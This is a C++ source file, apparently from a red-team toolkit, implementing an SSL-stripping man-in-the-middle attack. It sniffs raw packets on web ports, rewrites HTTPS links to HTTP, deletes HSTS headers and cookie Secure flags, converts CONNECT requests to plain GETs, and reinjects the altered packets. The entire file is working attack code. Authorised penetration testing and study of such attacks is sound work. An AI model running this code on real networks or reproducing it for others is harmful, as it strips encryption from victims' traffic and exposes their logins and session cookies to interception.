#include "ssl_strip.h"
#include "utils.h"

#include <sys/socket.h>
#include <linux/if_ether.h>
#include <linux/if_packet.h>
#include <net/if.h>
#include <netinet/in.h>
#include <netinet/ip.h>
#include <netinet/tcp.h>
#include <arpa/inet.h>
#include <unistd.h>
#include <cstring>
#include <vector>
#include <string>
#include <regex>

namespace redteam::mitm {

void ssl_strip_loop(const MitmConfig& config, const std::atomic<bool>& stopped) {
    int sock = socket(AF_PACKET, SOCK_RAW, htons(ETH_P_ALL));
    if (sock < 0) return;

    struct ifreq ifr{};
    strncpy(ifr.ifr_name, config.interface.c_str(), IFNAMSIZ - 1);
    ioctl(sock, SIOCGIFINDEX, &ifr);
    int ifindex = ifr.ifr_ifindex;

    ioctl(sock, SIOCGIFHWADDR, &ifr);
    uint8_t attacker_mac[6];
    memcpy(attacker_mac, ifr.ifr_hwaddr.sa_data, 6);

    struct sockaddr_ll addr{};
    addr.sll_family = AF_PACKET;
    addr.sll_ifindex = ifindex;
    addr.sll_protocol = htons(ETH_P_ALL);

    uint8_t buffer[65536];

    while (!stopped.load()) {
        fd_set read_fds;
        FD_ZERO(&read_fds);
        FD_SET(sock, &read_fds);

        timeval tv;
        tv.tv_sec = 1;
        tv.tv_usec = 0;

        int sel = select(sock + 1, &read_fds, nullptr, nullptr, &tv);
        if (sel <= 0) continue;

        ssize_t recv_len = recvfrom(sock, buffer, sizeof(buffer), 0, nullptr, nullptr);
        if (recv_len < static_cast<ssize_t>(sizeof(struct ether_header) + sizeof(struct iphdr) + sizeof(struct tcphdr))) continue;

        struct ether_header* eth = reinterpret_cast<struct ether_header*>(buffer);
        if (ntohs(eth->ether_type) != ETH_P_IP) continue;

        struct iphdr* ip = reinterpret_cast<struct iphdr*>(buffer + sizeof(struct ether_header));
        if (ip->protocol != IPPROTO_TCP) continue;

        struct tcphdr* tcp = reinterpret_cast<struct tcphdr*>(reinterpret_cast<uint8_t*>(ip) + ip->ihl * 4);
        uint16_t dst_port = ntohs(tcp->dest);
        uint16_t src_port = ntohs(tcp->source);

        if (dst_port != 80 && dst_port != 443 && dst_port != 8080 && dst_port != 8443) continue;

        uint8_t* payload = reinterpret_cast<uint8_t*>(tcp) + tcp->doff * 4;
        size_t payload_len = ntohs(ip->tot_len) - (ip->ihl * 4) - (tcp->doff * 4);
        if (payload_len == 0) continue;

        std::string http_payload(reinterpret_cast<char*>(payload), payload_len);

        // Strip HTTPS references from HTTP responses
        if (src_port == 80 || src_port == 443 || src_port == 8080 || src_port == 8443) {
            http_payload = strip_https(http_payload);
        }

        // Strip HTTPS from requests (downgrade to HTTP)
        if (dst_port == 443 || dst_port == 8443) {
            http_payload = downgrade_https(http_payload);
        }

        if (http_payload.size() != payload_len) {
            // Rebuild packet with modified payload
            size_t new_ip_len = ip->ihl * 4 + tcp->doff * 4 + http_payload.size();
            std::vector<uint8_t> new_packet(sizeof(struct ether_header) + new_ip_len);

            struct ether_header* new_eth = reinterpret_cast<struct ether_header*>(new_packet.data());
            memcpy(new_eth->ether_dhost, eth->ether_dhost, 6);
            memcpy(new_eth->ether_shost, attacker_mac, 6);
            new_eth->ether_type = htons(ETH_P_IP);

            struct iphdr* new_ip = reinterpret_cast<struct iphdr*>(new_packet.data() + sizeof(struct ether_header));
            memcpy(new_ip, ip, ip->ihl * 4);
            new_ip->tot_len = htons(new_ip_len);
            new_ip->check = 0;
            new_ip->check = checksum(reinterpret_cast<uint16_t*>(new_ip), ip->ihl * 4);

            struct tcphdr* new_tcp = reinterpret_cast<struct tcphdr*>(reinterpret_cast<uint8_t*>(new_ip) + ip->ihl * 4);
            memcpy(new_tcp, tcp, tcp->doff * 4);
            new_tcp->check = 0;

            memcpy(reinterpret_cast<uint8_t*>(new_tcp) + tcp->doff * 4, http_payload.data(), http_payload.size());

            // TCP checksum
            struct pseudo_header {
                uint32_t src;
                uint32_t dst;
                uint8_t zero;
                uint8_t proto;
                uint16_t len;
            } psh;
            psh.src = new_ip->saddr;
            psh.dst = new_ip->daddr;
            psh.zero = 0;
            psh.proto = IPPROTO_TCP;
            psh.len = htons(tcp->doff * 4 + http_payload.size());

            uint32_t sum = 0;
            uint16_t* ptr = reinterpret_cast<uint16_t*>(&psh);
            for (int i = 0; i < sizeof(psh) / 2; ++i) sum += ptr[i];
            ptr = reinterpret_cast<uint16_t*>(new_tcp);
            for (size_t i = 0; i < (tcp->doff * 4 + http_payload.size()) / 2; ++i) sum += ptr[i];
            if ((tcp->doff * 4 + http_payload.size()) % 2) sum += *reinterpret_cast<uint8_t*>(ptr + (tcp->doff * 4 + http_payload.size()) / 2);
            sum = (sum >> 16) + (sum & 0xFFFF);
            sum += (sum >> 16);
            new_tcp->check = ~sum;

            sendto(sock, new_packet.data(), new_packet.size(), 0,
                   reinterpret_cast<const struct sockaddr*>(&addr), sizeof(addr));
        }
    }

    close(sock);
}

std::string strip_https(const std::string& payload) {
    std::string result = payload;

    // Replace https:// with http:// in response body
    std::regex https_regex("https://", std::regex_constants::icase);
    result = std::regex_replace(result, https_regex, "http://");

    // Remove HSTS header
    std::regex hsts_regex("Strict-Transport-Security:.*\\r?\\n", std::regex_constants::icase);
    result = std::regex_replace(result, hsts_regex, "");

    // Remove Secure flag from cookies
    std::regex secure_regex(";\\s*Secure", std::regex_constants::icase);
    result = std::regex_replace(result, secure_regex, "");

    return result;
}

std::string downgrade_https(const std::string& payload) {
    std::string result = payload;

    // Change CONNECT to GET for HTTPS interception
    if (result.find("CONNECT ") == 0) {
        size_t host_end = result.find(":443");
        if (host_end != std::string::npos) {
            std::string host = result.substr(8, host_end - 8);
            result = "GET http://" + host + "/ HTTP/1.1\r\nHost: " + host + "\r\n\r\n";
        }
    }

    // Replace https:// with http:// in request
    std::regex https_regex("https://", std::regex_constants::icase);
    result = std::regex_replace(result, https_regex, "http://");

    return result;
}

} // namespace redteam::mitm